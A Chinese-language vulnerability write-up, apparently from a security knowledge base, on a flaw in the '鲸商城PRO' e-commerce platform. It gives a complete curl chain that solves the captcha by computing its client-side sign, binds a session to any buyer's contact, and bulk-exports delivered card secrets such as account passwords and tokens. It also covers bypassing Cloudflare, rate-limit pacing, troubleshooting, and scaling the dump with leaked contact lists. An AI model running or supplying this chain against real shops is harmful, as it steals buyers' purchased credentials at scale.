# 鲸商城PRO 买家端订单卡密导出链（exportCards / Order/info dump）

> 关联条目：kb 631（/shopApi/Order/list 验证码+ticket 跨店检索，本条的“前置跳板”）、kb 1012（captcha sign 离线自算 + DejaVu 模板）、kb 751（在售库存卡密口径，与本条的“已交付卡密”不同数据面）、kb 770（同接口并发会话错绑，非本条路线）。
> 本条只写差异部分：**已交付卡密（订单维度）的明文导出与批量口径**。

## 0. 一句话结论

`/shopApi/Order/list` 发出去的 ticket 只解决“你是不是人”，不解决“这单是不是你的”。
任何一张能自动解出的图形验证码 → ticket → 用**任意买家 contact** 检索并把会话绑到该 contact →
该 contact 名下**全部历史订单**的 `trade_no` 都能换出「已交付卡密」明文：

- `GET  /shopApi/Order/exportCards?trade_no=<trade_no>` → 纯文本（BOM 开头）
- `POST /shopApi/Order/info {"trade_no":"<trade_no>","dump":1}` → `data.response.cards[]`（整单全量）

无需账号、无需 Cookie 身份、无需支付、无需 query_password。

## 1. 前置

| 项 | 要求 |
|---|---|
| 目标 | 鲸商城PRO / 同类 ThinkPHP 8 商城，买家端 `/shopApi/`、商户端 `/merchantApi/common/` 免登录可达 |
| 凭据 | **零**账号；只需要一个**已知买家联系方式 contact**（邮箱/手机/QQ） |
| 验证码 | 4 字符 200x62 PNG，DejaVu Bold 系；`sign = md5(md5(code + ip) + "JING")`，盐在客户端 |
| 网络 | Cloudflare 后：`curl --noproxy '*'`（可 `--resolve <域>:443:<源站IP>` 钉源站），同一 Cookie jar 贯穿全程 |
| 速率 | 1.6~3.9s/发，过快触发 CF 1015 / 429 |

> 关键细节：ticket 由 **merchantApi** 的 `/merchantApi/common/captchaStart|captchaImg.html|captchaCheck.html` 签发，却可直接用于 **shopApi** 的 `/shopApi/Order/list` —— 跨控制器共用票，少一层校验。

## 2. 四步复现

```bash
T=https://<TARGET>
J=jar.txt; rm -f $J
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
C="curl -sk --noproxy '*' -m 25 -b $J -c $J -H User-Agent:$UA -H X-Requested-With:XMLHttpRequest"

# 1) 匿名开验证码会话（merchantApi 侧）
$C -H 'Content-Type: application/json' -X POST -d '{"code":""}' \
   "$T/index.php/merchantApi/common/captchaStart"
# => {"code":1,"data":{"img_url":"...captchaImg.html?key=A","check_url":"...captchaCheck.html?key=B","ip":"<IP>"}}

# 2) 同 jar 取图 → 离线 OCR 出 4 位码
$C "$T/index.php/merchantApi/common/captchaImg.html?key=A" -o cap.png
CODE=<解出的4位>; IP=<上一步回显的 ip>
SIGN=$(python3 -c "import hashlib,sys;m=lambda s:hashlib.md5(s.encode()).hexdigest();print(m(m('$CODE'+'$IP')+'JING'))")
$C -H 'Content-Type: application/json' \
   -X POST -d "{\"code\":\"$CODE\",\"sign\":\"$SIGN\"}" \
   "$T/index.php/merchantApi/common/captchaCheck.html?key=B"
# => {"code":1,"msg":"success","data":{"ticket":"<T>"}}

# 3) 用任意已知买家 contact 检索其全部订单（此调用同时把会话绑到该 contact）
$C -H 'Content-Type: application/json' \
   -X POST -d '{"status":999,"current":1,"pageSize":100,"keywords":"<买家contact>","ticket":"<T>"}' \
   "$T/index.php/shopApi/Order/list"
# => {"code":1,"data":{"total":N,"list":[{"trade_no":"JR...",...}]}}

# 4a) 订单卡密导出（纯文本）
$C "$T/index.php/shopApi/Order/exportCards?trade_no=<trade_no>"
# => 200 / 39B : "\ufeff卡密导出\n\n<账户>----<口令>"

# 4b) 等效通道：整单所有卡一次回吐
$C -H 'Content-Type: application/json' \
   -X POST -d '{"trade_no":"<trade_no>","dump":1}' \
   "$T/index.php/shopApi/Order/info"
# => {"code":1,"data":{"response":{"cards":["<卡1>","<卡2>",...]}}}
```

批量：每换一个 contact 需重新解一张验证码做一次 `Order/list` 绑定，然后遍历该次返回的 `trade_no` 逐单取卡。

## 3. 判据与负控

| 观察 | 判读 |
|---|---|
| `exportCards` 200 + BOM 开头纯文本「卡密导出」，行数 ≥1 | **命中**：已交付卡密明文导出 |
| `Order/info {"dump":1}` → `code:1` 且 `data.response.cards` 非空 | **命中**（等效） |
| `Order/info {"dump":1}` → 200/约 91B `{"code":0,"msg":"请使用联系方式重新查询后操作"}` | 该会话未绑定此单 contact：**这是负控形态，不是漏洞失败** |
| 商户端 `/merchantApi/Order/orderInfo`（普通商户 token）同单 → `cards:["代理商无查看卡密权限"]` | 对照：商户端有卡密权限控制，越权点在买家端 |
| `exportCards` 200 但空体 | 该单未交付/未完成，不是接口问题 |

**定性务必写准**：不是“任意 trade_no 无脑可读”，而是“**先以某个 contact 通过 Order/list 绑定会话 → 该 contact 名下全部订单可读**”。所以攻击门槛 = 拿到一个任意买家联系方式。

## 4. 数据面与规模

实测口径（脱敏后）：

- 7 个买家 contact 共 120 单，逐单取卡 → **175 条唯一卡密行 / 147 个唯一账号标识**；
- 内容形态：`COM编号+手机号` 成品号 142 条、接码平台 `link/token` 27 条、`账号----密码` 明文 4 条、`sms2api key` 1 条、纯手机号 1 条；
- 对比“在售库存”口径（kb 751 selectCards 的 42 条上限）为 **4.2 倍**，因为库存只是当前可售，本条是**已售出/已交付的历史全量**；
- 天花板 = 全平台订单量 × 每单卡数；只要手里有 contact 名单（例如商户端台账、客服记录、历史泄露），即可线性扩展。

## 5. 常见失败原因

1. **91B `code:0 请使用联系方式重新查询后操作`**：换了 jar / 没先做 `Order/list` 绑定 / contact 与订单上的联系方式不完全一致。
2. **403 + `cf-mitigated: challenge`**：走了本机代理，或客户端是 Python requests 默认 TLS 指纹；改 `curl --noproxy '*'`，或试 `/.well-known/..%2f` 前缀旁路。
3. **captchaCheck 一直 `code:0`**：`sign` 公式错（是 `md5(md5(code+ip)+"JING")`）、`ip` 用了出口自测值而非 `captchaStart` 回显值、或 ticket 已被上一次请求消费（一次性）。
4. **图片 0 字节**：`captchaImg` 没带同一个 `PHPSESSID`。
5. **路径大小写**：`merchantApi/common/captchaStart` 的 `Start` 为大写；`captchaImg.html` / `captchaCheck.html` 小写。`/index.php/` 前缀两条路径都可用。
6. **429 / CF 1015**：间隔过小，放慢到 ≥1.6s（源站直连建议 ≥3.9s）。

## 6. 影响与取证纪律

- 泄露的是**真实可用交付物**（账号口令、成品号、接码凭据），等同直接拿走已售资产，且可批量；
- 结合 kb 631（全平台订单检索）与 kb 1414/kb 771（商户台账取 contact / 店铺 token），可从“检索”升级为“按买家清单规模化导出”；
- 取证只取 1~2 单并脱敏（`<REDACTED>`），不要批量落盘他人在售/在用资产；报告里只给行数与分类统计。